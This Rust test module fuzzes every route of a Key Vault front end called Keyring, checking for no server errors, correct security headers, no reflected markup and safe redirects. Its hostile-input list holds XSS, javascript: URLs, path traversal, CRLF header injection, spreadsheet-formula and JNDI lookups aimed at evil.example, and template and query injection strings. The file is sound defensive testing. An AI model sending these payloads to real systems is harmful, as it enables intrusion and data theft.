//! Every route in the table, asked with hostile addresses, queries and form
//! fields. Whatever is sent, the answer is Keyring's own: no server error,
//! the security headers, nothing echoed as markup, and nothing but plain
//! names sent on to Key Vault.
//!
//! The routes are read from `src/routes/mod.rs`, so a new one is swept as
//! soon as it is added. Seeded: a failure prints the request that caused it.

use axum::http::{Method, Request, StatusCode};
use tower::ServiceExt;

use crate::bug_history_props::Rng;
use crate::support;

const ROUTES: &str = include_str!("../../src/routes/mod.rs");

/// (path pattern, has a GET, has a POST), with the vault routes under
/// `/v/{vault}`.
pub(crate) fn routes() -> Vec<(String, bool, bool)> {
    let vault_routes = ROUTES.find("fn vault_routes()").expect("the vault routes");
    let across = ROUTES.find("pub fn router(").expect("the router");
    let mut found = Vec::new();
    for (at, _) in ROUTES.match_indices(".route(") {
        let rest = ROUTES[at + ".route(".len()..].trim_start();
        let Some(path) = rest
            .strip_prefix('"')
            .and_then(|r| r.split_once('"'))
            .map(|(p, _)| p)
        else {
            continue;
        };
        // The handlers: up to the parenthesis that closes `.route(`.
        let mut depth = 1;
        let end = rest
            .char_indices()
            .find(|(_, c)| {
                depth += match c {
                    '(' => 1,
                    ')' => -1,
                    _ => 0,
                };
                depth == 0
            })
            .map(|(i, _)| i)
            .expect("a closed route");
        let handlers = &rest[path.len() + 2..end];
        let post = ["post(", "audited(", "any("]
            .iter()
            .any(|h| handlers.contains(h));
        let get = handlers.contains("get(") || handlers.contains("any(");
        let prefix = if (vault_routes..across).contains(&at) {
            "/v/{vault}"
        } else {
            ""
        };
        found.push((format!("{prefix}{path}"), get, post));
    }
    assert!(found.len() > 90, "found only {} routes", found.len());
    found
}

/// Marks what was sent, so it can be looked for in the page.
const MARK: &str = "zq7<x onx=1>\"'";

/// Values that have broken parsers, pages and logs elsewhere.
const HOSTILE: [&str; 30] = [
    "",
    " ",
    "0",
    "-1",
    "1",
    "99999999999999999999999",
    "NaN",
    "true",
    "on",
    MARK,
    "\"><script>alert(1)</script>",
    "javascript:alert(1)",
    "//evil.example/x",
    "https://evil.example/",
    "../../../etc/passwd",
    "..%2f..%2f",
    "%00",
    "\0",
    "\r\nSet-Cookie: a=b",
    "=HYPERLINK(\"https://evil.example\")",
    "' or 1=1 | project *",
    "${jndi:ldap://evil.example}",
    "{{7*7}}",
    "\u{202e}gnp.exe",
    "\u{1f511}\u{fe0f}",
    "e\u{301}\u{301}\u{301}",
    "db-password",
    "4633458b-17de-408a-b874-0445c86b69e6",
    "2026-02-31",
    "/v/kv-test/secrets",
];

/// Names the forms and addresses use, from the handlers' own structs.
const FIELDS: [&str; 62] = [
    "q",
    "tag",
    "status",
    "vault",
    "vaults",
    "version",
    "back",
    "role",
    "scope",
    "kind",
    "name",
    "type",
    "format",
    "window",
    "days",
    "page",
    "who",
    "action",
    "item",
    "until",
    "parity",
    "mine",
    "group",
    "schedule",
    "minutes",
    "older",
    "band",
    "show",
    "confirm_name",
    "value",
    "expires",
    "not_before",
    "content_type",
    "enabled",
    "state",
    "description",
    "owner",
    "notify",
    "reveal",
    "tag-name-1",
    "tag-value-1",
    "reason",
    "ticket",
    "justification",
    "ticket_number",
    "to_vault",
    "to_name",
    "principal",
    "seen",
    "op",
    "confirm_count",
    "common_name",
    "dns_names",
    "validity_months",
    "key_type",
    "rotate_after",
    "upload_id",
    "env-vault-1",
    "env-val-1",
    "return_to",
    "code",
    "updated",
];

/// Requests to each route: ten, or a 25th of `PROPTEST_CASES` for a longer
/// look (with `PROPTEST_SEED` for a different one).
fn rounds() -> usize {
    crate::bug_history_props::cases() / 25
}

fn encode(s: &str) -> String {
    url::form_urlencoded::byte_serialize(s.as_bytes()).collect()
}

/// `pattern` with each `{part}` filled in. With `real`, an item that is
/// there, live or deleted as the route expects; otherwise often one that
/// isn't, or a hostile name.
pub(crate) fn fill(r: &mut Rng, pattern: &str, real: bool) -> String {
    let deleted = pattern.contains("/deleted/");
    pattern
        .split('/')
        .map(|part| {
            if !part.starts_with('{') {
                return part.to_owned();
            }
            if !real && r.usize(4) == 0 {
                let v = *r.pick(&HOSTILE);
                // An empty part is another route.
                return if v.is_empty() {
                    "none".into()
                } else {
                    encode(v).replace('+', "%20")
                };
            }
            let swap = !real && r.usize(4) == 0;
            let (live, gone) = match part {
                "{vault}" => ("kv-test", "kv-test"),
                "{file}" => ("app.js", "nope.js"),
                _ if pattern.contains("/certificates/") => ("web-tls", "old-cert"),
                _ if pattern.contains("/keys/") => ("app-key", "old-key"),
                _ => ("db-password", "old-secret"),
            };
            if deleted != swap { gone } else { live }.to_owned()
        })
        .collect::<Vec<_>>()
        .join("/")
}

fn pairs(r: &mut Rng, most: usize) -> Vec<(&'static str, String)> {
    (0..r.usize(most + 1))
        .map(|_| {
            let name = *r.pick(&FIELDS);
            let value = match r.usize(12) {
                0 => "a".repeat(5_000),
                // Without the one character that Keyring's own words never
                // have: the page repeats what was typed.
                1 => r.utf8_string(40).replace('\u{2014}', "-"),
                _ => (*r.pick(&HOSTILE)).to_owned(),
            };
            (name, value)
        })
        .collect()
}

pub(crate) fn body_of(pairs: &[(&str, String)]) -> String {
    url::form_urlencoded::Serializer::new(String::new())
        .extend_pairs(pairs)
        .finish()
}

/// Everything true of any answer. Returns its status.
async fn check(w: &support::World, req: Request<axum::body::Body>, what: &str) -> StatusCode {
    let res = w.app.clone().oneshot(req).await.unwrap();
    let status = res.status();
    assert!(
        !status.is_server_error() || status == StatusCode::SERVICE_UNAVAILABLE,
        "{status}: {what}"
    );
    let header = |n: &str| {
        res.headers()
            .get(n)
            .map(|v| v.to_str().unwrap().to_owned())
            .unwrap_or_default()
    };
    let csp = header("content-security-policy");
    assert!(csp.contains("default-src 'none'"), "no CSP: {what}");
    assert_eq!(header("x-content-type-options"), "nosniff", "{what}");
    let location = header("location");
    assert!(
        location.is_empty()
            || (location.starts_with('/') && !location.starts_with("//"))
            || location.starts_with(&w.idp.authority()),
        "sent to {location}: {what}"
    );
    if header("content-type").starts_with("text/html") {
        let text = support::body_text(res).await;
        if what.starts_with("GET /reports/executive/export") {
            // A file to keep, with no menu to skip.
            assert_eq!(support::browser::structure_problem(&text), None, "{what}");
        } else if !what.starts_with("HEAD ") {
            crate::accessibility::page_basics(&text, what);
        }
        for bad in ["<x onx", "<script>alert"] {
            assert!(!text.contains(bad), "{bad} in the page: {what}");
        }
        // Typed text may sit in a field's value, never in an address.
        for attribute in ["href", "action", "src", "formaction"] {
            for bad in ["javascript:", "//evil", "https://evil", "=HYPER"] {
                assert!(
                    !text.contains(&format!(" {attribute}=\"{bad}")),
                    "{attribute} to {bad}: {what}"
                );
            }
        }
    }
    status
}

/// The sweep is only worth something if the requests get past the front
/// door: most of `answers` have to be more than "not found".
fn reached_the_handlers(answers: &[StatusCode], done: usize) {
    let count = |f: fn(&StatusCode) -> bool| answers.iter().filter(|s| f(s)).count();
    let missing = count(|s| *s == StatusCode::NOT_FOUND);
    let ok = count(|s| s.is_success() || s.is_redirection());
    assert!(
        missing * 2 < answers.len() && ok * 100 > answers.len() * done,
        "{missing} not found and {ok} done of {}",
        answers.len()
    );
}

/// Names Keyring puts in a Key Vault address are names Key Vault allows.
fn only_plain_names_reached_key_vault(w: &support::World) {
    for line in w.kv.state.log.lock().unwrap().iter() {
        let path = line.split_once(' ').map_or(line.as_str(), |(_, p)| p);
        let path = path.split('?').next().unwrap();
        assert!(
            path.split('/')
                .all(|p| p.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')),
            "sent to Key Vault: {line}"
        );
    }
}

/// The structure check says no to each thing it is there to catch, and yes
/// to a page that is fine.
#[test]
fn broken_markup_is_caught() {
    use support::browser::structure_problem;
    let page = |main: &str| {
        format!(
            "<!doctype html><html><body><a href=\"#main\">Skip</a>\
             <main id=\"main\">{main}</main></body></html>"
        )
    };
    let fine = "<h1>A</h1><p>b<br>c &lt; d</p><ul><li>e</li></ul>\
                <label for=\"q\">Q</label><input id=\"q\" name=\"q\"><textarea id=\"t\"><p></textarea>";
    assert_eq!(structure_problem(&page(fine)), None);
    for (bad, why) in [
        ("<div>", "closes"),
        ("</div>", "closes"),
        ("<p>a<div>b</div></p>", "<div> inside"),
        ("<ul><a href=\"/\">b</a></ul>", "straight inside <ul>"),
        (
            "<table><tbody><td>a</td></tbody></table>",
            "straight inside <tbody>",
        ),
        ("<a href=\"/\">a<button>b</button></a>", "<button> inside"),
        ("<p id=\"x\">a</p><p id=\"x\">b</p>", "twice"),
        ("<label for=\"gone\">a</label>", "nothing has the id"),
        (
            "<p aria-describedby=\"main gone\">a</p>",
            "nothing has the id",
        ),
        ("<a href=\"#gone\">a</a>", "nothing has the id"),
        ("a < b", "a bare <"),
        ("<!-- a", "comment left open"),
        ("<textarea>a", "left open"),
    ] {
        let problem = structure_problem(&page(bad)).unwrap_or_default();
        assert!(problem.contains(why), "{bad} gave {problem:?}");
    }
}

#[tokio::test]
async fn any_address_and_query_gets_an_answer() {
    sweep_addresses(crate::hardening::seeded().await).await;
    sweep_addresses(crate::hardening::seeded_strict().await).await;
}

async fn sweep_addresses(w: support::World) {
    let r = &mut Rng::from_env(0x5eed_0001);
    let mut answers = Vec::new();
    for (pattern, get, _) in routes() {
        if !get {
            continue;
        }
        for _ in 0..rounds() {
            let mut path = fill(r, &pattern, false);
            let query = pairs(r, 4);
            if !query.is_empty() {
                path = format!("{path}?{}", body_of(&query));
            }
            let method = if r.usize(8) == 0 {
                Method::HEAD
            } else {
                Method::GET
            };
            let what = format!("{method} {}", path.chars().take(400).collect::<String>());
            let req = Request::builder()
                .method(method)
                .uri(&path)
                .header("cookie", &w.cookie)
                .body(axum::body::Body::empty())
                .unwrap_or_else(|e| panic!("{e}: {what}"));
            answers.push(check(&w, req, &what).await);
        }
    }
    only_plain_names_reached_key_vault(&w);
    reached_the_handlers(&answers, 40);
}

/// The version and stamp the edit form for `path` would post, so an edit
/// isn't refused as out of date.
pub(crate) async fn shown_by(w: &support::World, path: &str) -> Vec<(&'static str, String)> {
    let (status, html) = w.page(path).await;
    if status != StatusCode::OK {
        return Vec::new();
    }
    ["version", "updated", "seen"]
        .into_iter()
        .filter_map(|n| Some((n, support::hidden_value(&html, n)?)))
        .collect()
}

#[tokio::test]
async fn any_form_gets_an_answer() {
    let r = &mut Rng::from_env(0x5eed_0002);
    let mut answers = Vec::new();
    for (pattern, _, post) in routes() {
        if !post {
            continue;
        }
        // Its own world: these change things, and one signs out.
        let mut w = crate::hardening::seeded().await;
        for n in 0..rounds() {
            if n == rounds() / 2 {
                w = crate::hardening::seeded_strict().await;
            }
            let path = fill(r, &pattern, n % 2 == 0);
            let mut form = pairs(r, if n % 2 == 0 { 3 } else { 12 });
            if n % 2 == 0 {
                // A body that would do it, with whatever was picked above
                // in its place: past the first check, into the handler.
                let strict = n >= rounds() / 2;
                if strict && r.usize(4) == 0 {
                    crate::hardening::signed_in_long_ago(&w);
                }
                let good = crate::hardening::form_that_works(&w, &path, strict).await;
                for (k, v) in good {
                    if !form.iter().any(|(name, _)| *name == k) {
                        form.push((k, v));
                    }
                }
            }
            form.push(("csrf", w.csrf.clone()));
            let what = format!(
                "POST {path} {}",
                form.iter()
                    .map(|(k, v)| format!("{k}={:?}", v.chars().take(60).collect::<String>()))
                    .collect::<Vec<_>>()
                    .join(" ")
            );
            let kind = match r.usize(12) {
                0 => "multipart/form-data; boundary=x",
                1 => "application/json",
                _ => "application/x-www-form-urlencoded",
            };
            let req = Request::post(&path)
                .header("origin", "http://localhost:3000")
                .header("cookie", &w.cookie)
                .header("content-type", kind)
                .body(axum::body::Body::from(body_of(&form)))
                .unwrap_or_else(|e| panic!("{e}: {what}"));
            let status = check(&w, req, &what).await;
            answers.push(status);
            if status.is_redirection() {
                // It worked, so the item may be gone: start again.
                only_plain_names_reached_key_vault(&w);
                w = if n < rounds() / 2 {
                    crate::hardening::seeded().await
                } else {
                    crate::hardening::seeded_strict().await
                };
            }
        }
        only_plain_names_reached_key_vault(&w);
    }
    reached_the_handlers(&answers, 20);
}

/// A form that answers with a page leaves its own address in the address
/// bar, as a reveal does, and sign-in returns to it. A visit there goes to
/// the page the form is on, never to a blank one, and changes nothing.
#[tokio::test]
async fn a_visit_to_a_forms_address_goes_to_the_page_the_form_is_on() {
    let w = crate::hardening::seeded().await;
    *w.arm.state.vaults.lock().unwrap() = vec![support::vault_row("kv-test", "sub-a", true)];
    w.kv.state.log.lock().unwrap().clear();
    let r = &mut Rng::from_env(0x5eed_0003);
    let mut seen = 0;
    for (pattern, get, _) in routes() {
        // Nobody is left at the sign-out form: it goes to a page.
        if get || pattern == "/auth/sign-out" {
            continue;
        }
        seen += 1;
        let form = fill(r, &pattern, true);
        let mut at = form.clone();
        for hops in 0.. {
            let res = w.get(&at).await;
            if res.status() == StatusCode::OK {
                assert!((1..=2).contains(&hops), "{form}: {hops} to {at}");
                break;
            }
            assert_eq!(res.status(), StatusCode::SEE_OTHER, "{form} went to {at}");
            let to = support::location(&res);
            assert!(at.starts_with(&to), "{at} went to {to}");
            at = to;
        }
    }
    assert!(seen > 15, "only {seen} addresses take a form alone");
    for line in w.kv.state.log.lock().unwrap().iter() {
        assert!(line.starts_with("GET "), "{line}");
    }
    let res = w
        .get("/v/kv-test/certificates/web-tls/pending/cancel")
        .await;
    let page = "/v/kv-test/certificates/web-tls";
    assert_eq!(support::location(&res), page);
}
